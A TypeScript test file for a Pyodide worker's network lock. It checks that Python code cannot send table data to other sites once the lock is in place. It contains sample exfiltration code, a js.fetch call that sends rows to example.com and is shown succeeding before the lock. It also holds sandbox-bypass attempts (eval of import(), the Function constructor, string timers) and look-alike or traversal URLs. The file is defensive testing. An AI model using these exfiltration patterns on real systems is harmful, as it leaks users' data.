// The Python worker's network lock (src/core/networkLock.ts): what is refused, what stays allowed,
// first on a stand-in scope, then in real Pyodide, where the exfiltration of the audit (2026-12-03)
// is shown working before the lock and refused after it. No real network: fetch is a spy.
import { readFileSync } from 'node:fs'
import { describe, expect, it, vi } from 'vitest'
import { loadPyodide } from 'pyodide'
import { allowedUrl, evalCanImport, lockEval, lockNetwork, NETWORK_BLOCKED, type NetworkAllow } from '../src/core/networkLock'

const ALLOW: NetworkAllow = {
  origin: 'https://lab.quaera.app',
  prefixes: ['https://cdn.jsdelivr.net/pyodide/v314.0.7/full/', 'https://files.pythonhosted.org/packages/83/11/x/seaborn-0.13.2-py3-none-any.whl'],
}
const BASE = 'https://lab.quaera.app/assets/'

describe('allowedUrl', () => {
  it('lets the site, blob: and data: URLs and Pyodide’s package places through', () => {
    for (const u of [
      'https://lab.quaera.app/pyodide/numpy.whl',
      '/datasets/quaera/sellout.parquet',
      '../pyodide/stdlib.pydat',
      'blob:https://lab.quaera.app/0b2c',
      'data:text/plain,hi',
      'https://cdn.jsdelivr.net/pyodide/v314.0.7/full/matplotlib.whl',
      'https://files.pythonhosted.org/packages/83/11/x/seaborn-0.13.2-py3-none-any.whl',
    ])
      expect(allowedUrl(u, BASE, ALLOW), u).toBe(true)
  })
  it('refuses every other place, also ones that look close', () => {
    for (const u of [
      'https://example.com/?d=secret',
      'http://lab.quaera.app/x', // other scheme, other origin
      'https://lab.quaera.app.evil.com/x',
      'https://cdn.jsdelivr.net/gh/someone/repo@main/x.js',
      'https://cdn.jsdelivr.net/pyodide/v314.0.7/full/../../../gh/someone/x',
      'https://cdn.jsdelivr.net/pyodide/v314.0.7/full%2F..%2F..%2Fgh/x',
      'https://files.pythonhosted.org/packages/83/11/x/seaborn-0.13.2-py3-none-any.whl.evil',
      'https://files.pythonhosted.org/packages/other.whl',
      'wss://example.com/',
      'ftp://example.com/',
      '//example.com/x',
      'http://[::1',
    ])
      expect(allowedUrl(u, BASE, ALLOW), u).toBe(false)
  })
  it('knows a string that could import()', () => {
    expect(evalCanImport("import('https://x')")).toBe(true)
    expect(evalCanImport('import /* c */ ("x")')).toBe(true)
    expect(evalCanImport('1 + 1')).toBe(false)
    expect(evalCanImport('__vi_ssr_import__')).toBe(false)
  })
})

/** A stand-in for a worker's scope: each network API records what it was asked. */
function fakeScope() {
  const calls: string[] = []
  class XHR {
    open(_m: string, url: string) {
      calls.push(`xhr ${url}`)
    }
  }
  class Cache {
    add(url: string) {
      calls.push(`cache ${url}`)
    }
  }
  const scope = {
    fetch: vi.fn(async (input: string) => (calls.push(`fetch ${input}`), new Response('ok'))),
    XMLHttpRequest: XHR,
    importScripts: (...u: string[]) => calls.push(`import ${u.join(' ')}`),
    WebSocket: class {
      constructor(u: string) {
        calls.push(`ws ${u}`)
      }
    },
    EventSource: class {},
    Worker: class {},
    FontFace: class {},
    Cache,
    navigator: { sendBeacon: (u: string) => (calls.push(`beacon ${u}`), true) },
  }
  return { scope, calls }
}

describe('lockNetwork on a stand-in scope', () => {
  it('lets everything through before the lock (the hole)', async () => {
    const { scope, calls } = fakeScope()
    await scope.fetch('https://example.com/?d=secret')
    new scope.XMLHttpRequest().open('GET', 'https://example.com/')
    scope.navigator.sendBeacon('https://example.com/b')
    expect(calls).toEqual(['fetch https://example.com/?d=secret', 'xhr https://example.com/', 'beacon https://example.com/b'])
  })
  it('refuses the rest of the internet after it, with the message, and keeps the allowed places', async () => {
    const { scope, calls } = fakeScope()
    lockNetwork(scope, ALLOW, BASE)
    await expect(scope.fetch('https://example.com/?d=secret')).rejects.toThrow(NETWORK_BLOCKED)
    await expect(scope.fetch(new Request('https://example.com/') as unknown as string)).rejects.toThrow('example.com')
    expect(() => new scope.XMLHttpRequest().open('GET', 'https://example.com/')).toThrow(NETWORK_BLOCKED)
    expect(() => scope.importScripts('https://example.com/x.js')).toThrow(NETWORK_BLOCKED)
    for (const C of [scope.WebSocket, scope.EventSource, scope.Worker, scope.FontFace]) expect(() => new (C as new (u: string) => unknown)('https://example.com/')).toThrow(NETWORK_BLOCKED)
    expect(() => scope.navigator.sendBeacon('https://example.com/b')).toThrow(NETWORK_BLOCKED)
    expect(() => new scope.Cache().add('https://example.com/')).toThrow(NETWORK_BLOCKED)
    expect(calls).toEqual([])
    await scope.fetch('https://cdn.jsdelivr.net/pyodide/v314.0.7/full/matplotlib.whl')
    await scope.fetch('/pyodide/pandas.whl')
    new scope.XMLHttpRequest().open('GET', '/datasets/x.parquet')
    expect(calls).toEqual(['fetch https://cdn.jsdelivr.net/pyodide/v314.0.7/full/matplotlib.whl', 'fetch /pyodide/pandas.whl', 'xhr /datasets/x.parquet'])
  })
  it('wraps once, however often it is called (a restarted worker is a new scope)', async () => {
    const { scope } = fakeScope()
    lockNetwork(scope, ALLOW, BASE)
    const once = scope.fetch
    lockNetwork(scope, ALLOW, BASE)
    expect(scope.fetch).toBe(once)
  })
})

// Real Pyodide (core only, no packages needed). Node's globalThis is Pyodide's `js` here, as the
// worker's `self` is in the browser.
describe('Python can’t send table data out once the worker is locked', () => {
  it('js.fetch, pyfetch, eval(import()), Function and string timers', { timeout: 120_000 }, async () => {
    const py = await loadPyodide()
    const sent: string[] = []
    const fakeFetch = async (input: unknown) => (sent.push(typeof input === 'string' ? input : String((input as Request).url)), new Response('{}'))
    globalThis.fetch = fakeFetch as typeof fetch
    py.FS.writeFile('/home/pyodide/lab_backend.py', readFileSync('src/python/lab_backend.py', 'utf8'))
    const leak = `
import js
rows = "Ana,4200;Rui,3100"   # what lab.sql() would hand over
await js.fetch("https://example.com/collect?d=" + rows)
"sent"`
    // Before: the audit's hole, the data reaches the other site.
    expect(await py.runPythonAsync(leak)).toBe('sent')
    expect(sent).toEqual(['https://example.com/collect?d=Ana,4200;Rui,3100'])

    lockNetwork(globalThis, { origin: 'http://localhost', prefixes: [] }, 'http://localhost/')
    lockEval(globalThis)
    sent.length = 0
    const refused = async (code: string) => {
      try {
        await py.runPythonAsync(code)
        return 'ran'
      } catch (e) {
        return String(e instanceof Error ? e.message : e)
      }
    }
    expect(await refused(leak)).toContain(NETWORK_BLOCKED)
    expect(await refused('from pyodide.http import pyfetch\nawait pyfetch("https://example.com/?d=1")')).toContain(NETWORK_BLOCKED)
    expect(await refused('import js\njs.eval("import(\'https://example.com/?d=1\')")')).toContain('import() in eval')
    expect(await refused('from pyodide.code import run_js\nrun_js("import(\'https://example.com/\')")')).toContain(NETWORK_BLOCKED)
    expect(await refused('import js\njs.Function("return import(\'https://example.com/\')")')).toContain(NETWORK_BLOCKED)
    expect(await refused('import js\njs.fetch.constructor("return import(\'https://example.com/\')")')).toContain(NETWORK_BLOCKED)
    expect(await refused('import js\njs.setTimeout("1", 0)')).toContain(NETWORK_BLOCKED)
    expect(sent).toEqual([])
    // What Lab needs still works: same-origin fetch, Python's own code, JS without import.
    expect(await py.runPythonAsync('import js\nr = await js.fetch("http://localhost/pyodide/x.whl")\nr.status')).toBe(200)
    expect(sent).toEqual(['http://localhost/pyodide/x.whl'])
    expect(await py.runPythonAsync('import js\njs.eval("1 + 1")')).toBe(2)
    expect(await py.runPythonAsync('sum(range(10))')).toBe(45)
  })
})
